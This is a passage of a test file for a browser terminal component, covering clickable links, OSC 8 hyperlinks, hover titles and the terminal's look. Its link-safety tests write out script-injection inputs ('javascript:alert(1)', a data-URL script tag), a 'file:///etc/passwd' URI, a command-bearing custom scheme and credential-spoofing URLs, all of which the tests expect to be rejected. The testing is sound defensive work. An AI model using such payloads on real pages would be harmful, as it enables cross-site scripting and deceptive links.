    hover?: (event: MouseEvent, uri: string) => void
    leave?: (event: MouseEvent, uri: string) => void
  }
  const doorOf = () => xterm.terms[0]!.options.linkHandler as Door | undefined

  it('finds URLs and paths with a line, and leaves words and versions alone', () => {
    useClientSettings.setState({ editor: 'vscode', editorSsh: '' })
    const found = linksIn(
      'see https://example.com/a, then src/app.ts:3 not make v1.2.3',
      '/work/repo',
    )
    expect(found.map((l) => l.text)).toEqual([
      'https://example.com/a',
      'src/app.ts:3',
    ])
    expect(found[0]?.external).toBe(true)
    expect(found[1]?.href).toContain('/work/repo/src/app.ts')
    expect(found[1]?.href).toContain(':3')
  })

  it('makes a link only of an http or https address a browser can open', () => {
    const found = linksIn('see https://[oops then https://example.com/a', null)
    expect(found.map((l) => l.href)).toEqual(['https://example.com/a'])
  })

  // C5 (area 4932): a link is reachable by keyboard. The key lists the links on screen and Enter opens the
  // one chosen, through the same door as a click: a new tab that cannot reach this page.
  it('lists the links on screen from the keyboard and opens the one chosen', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    await openIt()
    const term = xterm.terms[0]!
    term.lines = ['see https://example.com/a and https://example.com/b']
    const links = new KeyboardEvent('keydown', {
      bubbles: true,
      key: 'L',
      code: 'KeyL',
      altKey: true,
      shiftKey: true,
    })
    act(() => void term.textarea.dispatchEvent(links))
    const list = await screen.findByRole('dialog')
    const options = within(list).getAllByRole('option')
    expect(options.map((o) => o.textContent)).toEqual([
      'https://example.com/a',
      'https://example.com/b',
    ])
    const user = userEvent.setup()
    await user.keyboard('{ArrowDown}{Enter}')
    expect(open).toHaveBeenCalledWith(
      'https://example.com/b',
      '_blank',
      'noopener,noreferrer',
    )
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull())
  })

  it('opens a clicked address in a new tab only when it is http or https', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    await openIt()
    const click = xterm.webLinks[0]!
    const event = new MouseEvent('click')
    click(event, 'https://[oops')
    click(event, 'ftp://example.com/a')
    expect(open).not.toHaveBeenCalled()
    click(event, 'https://example.com/a')
    expect(open).toHaveBeenCalledWith(
      'https://example.com/a',
      '_blank',
      'noopener,noreferrer',
    )
  })

  it('opens a hyperlink a program names (OSC 8) only when it is http or https, with no prompt', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    const confirm = vi.spyOn(window, 'confirm').mockReturnValue(true)
    const page = window.location.href
    await openIt()
    // The handler the store gives the screen for such a link: the output names the
    // address, so it goes through the same door as a printed one.
    const door = doorOf()
    expect(door?.activate).toBeTypeOf('function')
    const event = new MouseEvent('click')
    for (const uri of [
      'javascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'file:///etc/passwd',
      'olivares-x://run?cmd=whoami',
    ])
      door!.activate(event, uri)
    expect(open).not.toHaveBeenCalled()
    expect(window.location.href).toBe(page)
    door!.activate(event, 'https://example.com/a')
    door!.activate(event, 'http://example.com/b')
    expect(open.mock.calls).toEqual([
      ['https://example.com/a', '_blank', 'noopener,noreferrer'],
      ['http://example.com/b', '_blank', 'noopener,noreferrer'],
    ])
    expect(confirm).not.toHaveBeenCalled()
  })

  it('opens the address a browser reads, not the text it was written as', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    await openIt()
    const event = new MouseEvent('click')
    // A printed address (the web links addon) and one a program names (OSC 8).
    for (const click of [xterm.webLinks[0]!, doorOf()!.activate]) {
      open.mockClear()
      click(event, 'JAVASCRIPT:alert(1)')
      expect(open).not.toHaveBeenCalled()
      // Opened as written, this would be a path of the console's own page.
      click(event, 'https:example.com/a')
      click(event, '  https://example.com/b')
      expect(open.mock.calls).toEqual([
        ['https://example.com/a', '_blank', 'noopener,noreferrer'],
        ['https://example.com/b', '_blank', 'noopener,noreferrer'],
      ])
    }
    const [printed] = linksIn('see HTTPS://Example.com/c', null)
    expect(printed?.text).toBe('HTTPS://Example.com/c')
    expect(printed?.href).toBe('https://example.com/c')
  })

  it('shows the address a hyperlink (OSC 8) opens while the pointer is on it', async () => {
    await openIt()
    const door = doorOf()!
    const event = new MouseEvent('mouseover')
    const screenOf = screen.getByTestId('terminal-screen')
    expect(door.hover).toBeTypeOf('function')
    door.hover!(event, 'https:example.com/docs')
    expect(screenOf).toContainElement(
      screen.getByTitle('example.com · https://example.com/docs'),
    )
    door.leave!(event, 'https:example.com/docs')
    expect(screen.queryByTitle(/example\.com/)).toBeNull()
    // An address that would not open is not named either.
    door.hover!(event, 'javascript:alert(1)')
    expect(screen.queryByTitle(/javascript/i)).toBeNull()
  })

  it('names the host first, and no user name or password, on a hyperlink (OSC 8)', async () => {
    await openIt()
    const door = doorOf()!
    const event = new MouseEvent('mouseover')
    // The words before "@" read as a host, and are not the host the link opens.
    door.hover!(event, 'https://docs.example.com@example.net/login')
    expect(
      screen.getByTitle('example.net · https://example.net/login'),
    ).toBeInTheDocument()
    door.leave!(event, 'https://docs.example.com@example.net/login')
    door.hover!(event, 'https://ana:s3cret@example.com:8443/x')
    expect(
      screen.getByTitle('example.com:8443 · https://example.com:8443/x'),
    ).toBeInTheDocument()
    expect(screen.queryByTitle(/s3cret/)).toBeNull()
  })

  it('opens an address without the user name and password it carries, the one the pointer names', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    await openIt()
    const event = new MouseEvent('click')
    // A printed address (the web links addon) and one a program names (OSC 8).
    for (const click of [xterm.webLinks[0]!, doorOf()!.activate]) {
      open.mockClear()
      click(event, 'https://ana:s3cret@example.com:8443/x')
      click(event, 'https://docs.example.com@example.net/login')
      expect(open.mock.calls).toEqual([
        ['https://example.com:8443/x', '_blank', 'noopener,noreferrer'],
        ['https://example.net/login', '_blank', 'noopener,noreferrer'],
      ])
    }
  })

  it('lists a printed address for the keyboard and opens it without its user name and password', async () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    const user = await openIt()
    const term = xterm.terms[0]!
    term.lines = ['see https://ana:s3cret@example.com/x']
    expect(linksIn(term.lines[0]!, null).map((l) => l.href)).toEqual([
      'https://example.com/x',
    ])
    const key = new KeyboardEvent('keydown', {
      key: 'L',
      code: 'KeyL',
      altKey: true,
      shiftKey: true,
      bubbles: true,
    })
    act(() => void term.textarea.dispatchEvent(key))
    await user.click(
      await screen.findByRole('option', { name: /example\.com/ }),
    )
    expect(open.mock.calls).toEqual([
      ['https://example.com/x', '_blank', 'noopener,noreferrer'],
    ])
  })

  it('names no address once the screen is put away with the pointer on a hyperlink', async () => {
    const user = userEvent.setup()
    const first = render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    doorOf()!.hover!(new MouseEvent('mouseover'), 'https://example.com/docs')
    expect(screen.getByTitle(/example\.com\/docs/)).toBeInTheDocument()
    // Another session is shown with the pointer still on the link: no leave comes.
    first.unmount()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() =>
      expect(screen.getByTestId('terminal-screen')).toContainElement(
        xterm.terms[0]!.textarea,
      ),
    )
    expect(screen.queryByTitle(/example\.com/)).toBeNull()
  })

  it('makes a path clickable and lists what is on screen for the keyboard', async () => {
    useClientSettings.setState({ editor: 'vscode', editorSsh: '' })
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    const user = userEvent.setup()
    function Rooted() {
      useTerminalGroup('ws_1', '/work/repo')
      return <SessionTerminal workspaceRef="ws_1" />
    }
    render(<Rooted />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    const term = xterm.terms[0]!
    term.lines = ['failed at src/app.ts:3 see https://example.com']

    let row: { text: string }[] | undefined
    term.linkProviders[0]!.provideLinks(1, (l) => (row = l))
    expect(row?.map((l) => l.text)).toEqual(['src/app.ts:3'])

    const key = new KeyboardEvent('keydown', {
      key: 'L',
      code: 'KeyL',
      altKey: true,
      shiftKey: true,
      bubbles: true,
    })
    expect(term.keys[0]!(key)).toBe(false) // not typed into the shell
    act(() => void term.textarea.dispatchEvent(key))
    await user.click(
      await screen.findByRole('option', { name: /example\.com/ }),
    )
    // The address as a browser reads it.
    expect(open).toHaveBeenCalledWith(
      'https://example.com/',
      '_blank',
      'noopener,noreferrer',
    )
  })
})

describe('the look of a terminal', () => {
  const root = document.documentElement.style
  // The host's place (the folder's name) and its own control at the end.
  function Hosted() {
    const group = useTerminalGroup('ws_1')
    return (
      <TerminalPanel
        group={group}
        place={<span>portal</span>}
        trail={<button type="button">Hide</button>}
      />
    )
  }
  afterEach(() => {
    root.removeProperty('--well')
    root.removeProperty('--frame')
  })

  // The terminal reads as the wells do: the output of a command in the conversation and the
  // shell it could come from stand in the same recess, with no other chrome than its title row.
  it('paints its screen the color of the wells, whatever the frame is', async () => {
    root.setProperty('--frame', 'rgb(1, 1, 1)')
    root.setProperty('--well', 'rgb(2, 2, 2)')
    await openIt()
    expect(xterm.terms[0]!.options.theme).toMatchObject({
      background: 'rgb(2, 2, 2)',
      cursorAccent: 'rgb(2, 2, 2)',
    })
  })

  it('holds its screen on the well token, as every well does', async () => {
    await openIt()
    const host = screen.getByTestId('terminal-screen')
    expect(host).toHaveClass('bg-well')
    expect(host.className).not.toContain('bg-frame')
  })

  it('draws its text in the console mono face, never a face of its own', async () => {
    vi.spyOn(window, 'getComputedStyle').mockImplementation(
      (el: Element) =>
        ({
          fontFamily: el.classList.contains('font-mono')
            ? "'JetBrains Mono', monospace"
            : '',
          getPropertyValue: () => '',
        }) as unknown as CSSStyleDeclaration,
    )
    // A letter of the Latin, the extended Latin and the Cyrillic part: the browser loads a part
    // for a character of its range, and the canvas keeps the first glyph it drew.
    const load = vi.fn(() => Promise.resolve([]))
    Object.defineProperty(document, 'fonts', {
      configurable: true,
      value: { load },
    })
    try {
      expect(await terminalFont()).toBe("'JetBrains Mono', monospace")
      expect(load).toHaveBeenCalledWith(
        "13px 'JetBrains Mono', monospace",
        'a\u0101\u0431',
      )
    } finally {
      Reflect.deleteProperty(document, 'fonts')
    }
    await openIt()
    expect(xterm.terms[0]!.options.fontFamily).toBe(
      "'JetBrains Mono', monospace",
    )
  })

  it('leads its title row with the tabs, then the folder and shell, quiet, then the controls', async () => {
    vi.mocked(agentOpsApi.startTerminal).mockResolvedValueOnce({
      terminal: 'term_1',
      confinement: 'landlock',
      confinement_reason: '',
      idle_seconds: 0,
      reconnect_seconds: 0,
      shell: 'bash',
    })
    const user = userEvent.setup()
    render(<Hosted />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await screen.findByText('bash')
    const inOrder = [
      screen.getByRole('tablist', { name: 'Terminals' }),
      screen.getByRole('button', { name: 'New terminal' }),
      screen.getByText('portal'),
      screen.getByText('bash'),
      screen.getByRole('button', { name: 'Split' }),
      screen.getByRole('button', { name: 'Close Terminal 1' }),
      screen.getByRole('button', { name: 'Hide' }),
    ]
    // The order in the page is the order on screen and on the keyboard.
    const all = [...document.body.querySelectorAll('*')]
    const at = inOrder.map((el) => all.indexOf(el))
    expect(at).toEqual([...at].sort((a, b) => a - b))
  })

  it('names its place and controls on a pane before its first terminal, as after it', () => {
    render(<Hosted />)
    const bar = screen.getByRole('button', { name: 'Hide' }).parentElement!
    expect(bar).toContainElement(screen.getByText('portal'))
    expect(bar.className).toMatch(/bg-\[var\(--pane/)
    expect(bar.className).toMatch(/\bborder-b\b/)
    // Its one action stays, under the bar.
    expect(bar).not.toContainElement(
      screen.getByRole('button', { name: 'Open terminal' }),
    )
  })

  it('brings a newly opened terminal panel and screen into view before focusing', async () => {
    const scrolled: { target: Element; options: unknown }[] = []
    const orig = Element.prototype.scrollIntoView
    Element.prototype.scrollIntoView = function (
      this: Element,
      options?: boolean | ScrollIntoViewOptions,
    ) {
      scrolled.push({ target: this, options })
    }
    try {
      await openIt()
      const panel = screen.getByTestId('session-terminal')
      const host = screen.getByTestId('terminal-screen')
      await waitFor(() =>
        expect(scrolled).toContainEqual({
          target: host,
          options: { block: 'nearest' },
        }),
      )
      expect(scrolled).toContainEqual({
        target: panel,
        options: { block: 'nearest' },
      })
      expect(xterm.terms[0]!.focused).toBeGreaterThan(0)
    } finally {
      Element.prototype.scrollIntoView = orig
    }
  })
})
